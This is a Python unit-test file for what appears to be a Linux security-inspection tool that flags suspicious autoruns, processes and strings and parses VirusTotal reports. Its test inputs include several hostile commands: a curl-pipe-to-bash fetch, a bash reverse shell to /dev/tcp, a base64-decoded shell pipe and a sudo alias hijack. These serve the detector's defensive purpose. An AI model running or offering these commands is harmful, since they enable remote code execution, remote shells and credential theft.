"""Pruebas de la lógica pura (sin Qt, salvo parse_ports)."""

import os
import stat
import tempfile
import unittest
from unittest import mock

from atalaya.services import autoruns, describe, network, processes, strings, trust, virustotal
from atalaya.services.findings import Flag, Severity


class CommandHeuristics(unittest.TestCase):
    def sev(self, cmd):
        return max((f.severity for f in autoruns.command_flags(cmd)), default=Severity.INFO)

    def test_curl_pipe_sh(self):
        self.assertEqual(self.sev("curl -s http://x.y/a | bash"), Severity.HIGH)

    def test_reverse_shell(self):
        self.assertEqual(self.sev("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"), Severity.HIGH)

    def test_base64(self):
        self.assertEqual(self.sev("echo aGk= | base64 -d | sh"), Severity.HIGH)

    def test_tmp_executable(self):
        self.assertEqual(self.sev("/tmp/.x/payload --daemon"), Severity.HIGH)

    def test_normal_command(self):
        self.assertLess(self.sev("/usr/bin/true"), Severity.MEDIUM)

    def test_command_executable(self):
        self.assertEqual(autoruns.command_executable("-/usr/bin/foo --bar"), "/usr/bin/foo")
        self.assertEqual(autoruns.command_executable("FOO=1 /opt/x/y a"), "/opt/x/y")

    def test_shell_alias_sudo(self):
        flags = autoruns.shell_line_flags("alias sudo='/tmp/steal'")
        self.assertTrue(any(f.severity == Severity.HIGH for f in flags))
        self.assertEqual(autoruns.shell_line_flags("# alias sudo=x"), [])


class Crontab(unittest.TestCase):
    def test_user_and_system(self):
        user = "SHELL=/bin/sh\n# c\n*/5 * * * * /usr/bin/a --x\n@reboot /b\n"
        self.assertEqual(autoruns.parse_crontab(user, False), ["/usr/bin/a --x", "/b"])
        system = "17 * * * * root cd / && run-parts /etc/cron.hourly\n"
        self.assertEqual(autoruns.parse_crontab(system, True), ["cd / && run-parts /etc/cron.hourly"])

    def test_desktop(self):
        de = autoruns.parse_desktop("[Desktop Entry]\nName=X\nExec=x %U\nHidden=true\n[Action a]\nName=Y")
        self.assertEqual(de["Name"], "X")
        self.assertEqual(de["Hidden"], "true")


class ProcessHeuristics(unittest.TestCase):
    def test_deleted_and_memfd(self):
        f = processes.assess("x", "/usr/bin/x (deleted)", ["x"], {}, 1000, False)
        self.assertTrue(any(x.severity == Severity.HIGH for x in f))
        f = processes.assess("x", "/memfd:abc (deleted)", ["x"], {}, 1000, False)
        self.assertTrue(any("memoria" in x.reason for x in f))

    def test_fake_kernel_thread(self):
        f = processes.assess("[kworker/0:1]", "/tmp/k", ["[kworker/0:1]"], {}, 0, False)
        self.assertEqual(max(x.severity for x in f), Severity.HIGH)

    def test_ld_preload(self):
        f = processes.assess("x", "", ["x"], {"LD_PRELOAD": "/tmp/a.so"}, 1000, False)
        self.assertTrue(any("LD_PRELOAD" in x.reason for x in f))

    def test_kernel_thread_clean(self):
        self.assertEqual(processes.assess("kworker", "", [], None, 0, True), [])


class Strings(unittest.TestCase):
    def test_ascii_and_wide(self):
        data = b"\x00\x01hello world\x01\x01" + "wide string".encode("utf-16-le") + b"\x00\x00"
        found = {s.text for s in strings.extract(data, 5)}
        self.assertIn("hello world", found)
        self.assertIn("wide string", found)

    def test_tags(self):
        self.assertEqual(strings.classify("http://evil.example/x"), "URL")
        self.assertEqual(strings.classify("connect 10.0.0.1"), "IP")
        self.assertEqual(strings.classify("bash -i >& /dev/tcp/x"), "Shell")
        self.assertEqual(strings.classify("hola"), "")


class VirusTotal(unittest.TestCase):
    def test_parse_report(self):
        payload = {"data": {"attributes": {
            "last_analysis_stats": {"malicious": 5, "suspicious": 1, "harmless": 0, "undetected": 60},
            "last_analysis_results": {"A": {"category": "malicious", "result": "Trojan.X"},
                                      "B": {"category": "undetected", "result": None}},
            "names": ["a.out"],
            "popular_threat_classification": {"suggested_threat_label": "trojan.x"}}}}
        r = virustotal.parse_report("0" * 64, payload)
        self.assertEqual((r.malicious, r.total, r.label), (5, 66, "trojan.x"))
        self.assertEqual(r.detections, [("A", "Trojan.X")])

    def test_invalid_hash(self):
        with self.assertRaises(virustotal.VTError):
            virustotal.lookup("nohash", key="k")

    def test_key_file_is_private(self):
        with tempfile.TemporaryDirectory() as d, mock.patch.dict(os.environ, {"XDG_CONFIG_HOME": d}):
            virustotal.save_key("abc")
            mode = stat.S_IMODE(virustotal.key_path().stat().st_mode)
            self.assertEqual(mode, 0o600)
            os.environ.pop("VT_API_KEY", None)
            self.assertEqual(virustotal.load_key(), "abc")

    def test_sha256(self):
        with tempfile.NamedTemporaryFile() as f:
            f.write(b"abc")
            f.flush()
            self.assertEqual(virustotal.sha256_file(f.name),
                             "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")


class Trust(unittest.TestCase):
    def test_high_never_hidden(self):
        with mock.patch.object(trust, "is_trusted", return_value=True):
            self.assertFalse(trust.hideable(True, "k", [Flag(Severity.HIGH, "x")]))
            self.assertTrue(trust.hideable(False, "k", [Flag(Severity.LOW, "x")]))

    def test_user_list_roundtrip(self):
        with tempfile.TemporaryDirectory() as d, mock.patch.dict(os.environ, {"XDG_CONFIG_HOME": d}):
            trust._trusted = None
            trust.set_trusted("a", True)
            trust._trusted = None  # forzar relectura del disco
            self.assertTrue(trust.is_trusted("a"))
            trust.set_trusted("a", False)
            self.assertFalse(trust.is_trusted("a"))
            trust._trusted = None


class Describe(unittest.TestCase):
    def test_known(self):
        self.assertIn("red", describe.known("NetworkManager.service"))
        self.assertIn("kernel", describe.known("kworker/3:1-events"))
        self.assertEqual(describe.known("algo-desconocido"), "")

    def test_interpreter_not_described(self):
        self.assertEqual(describe.one_line("mi-hook", "/usr/bin/bash"), "")


class Network(unittest.TestCase):
    def test_public(self):
        self.assertTrue(network.is_public("8.8.8.8"))
        self.assertFalse(network.is_public("192.168.1.10"))

    def test_parse_ports(self):
        from atalaya.ui.network_page import parse_ports
        self.assertEqual(parse_ports("22, 80"), {22, 80})
        self.assertEqual(parse_ports(":443"), {443})
        self.assertEqual(parse_ports("8000-8002"), {8000, 8001, 8002})
        self.assertIsNone(parse_ports(""))
        self.assertIsNone(parse_ports("abc"))
        self.assertIsNone(parse_ports("70000"))


if __name__ == "__main__":
    unittest.main()
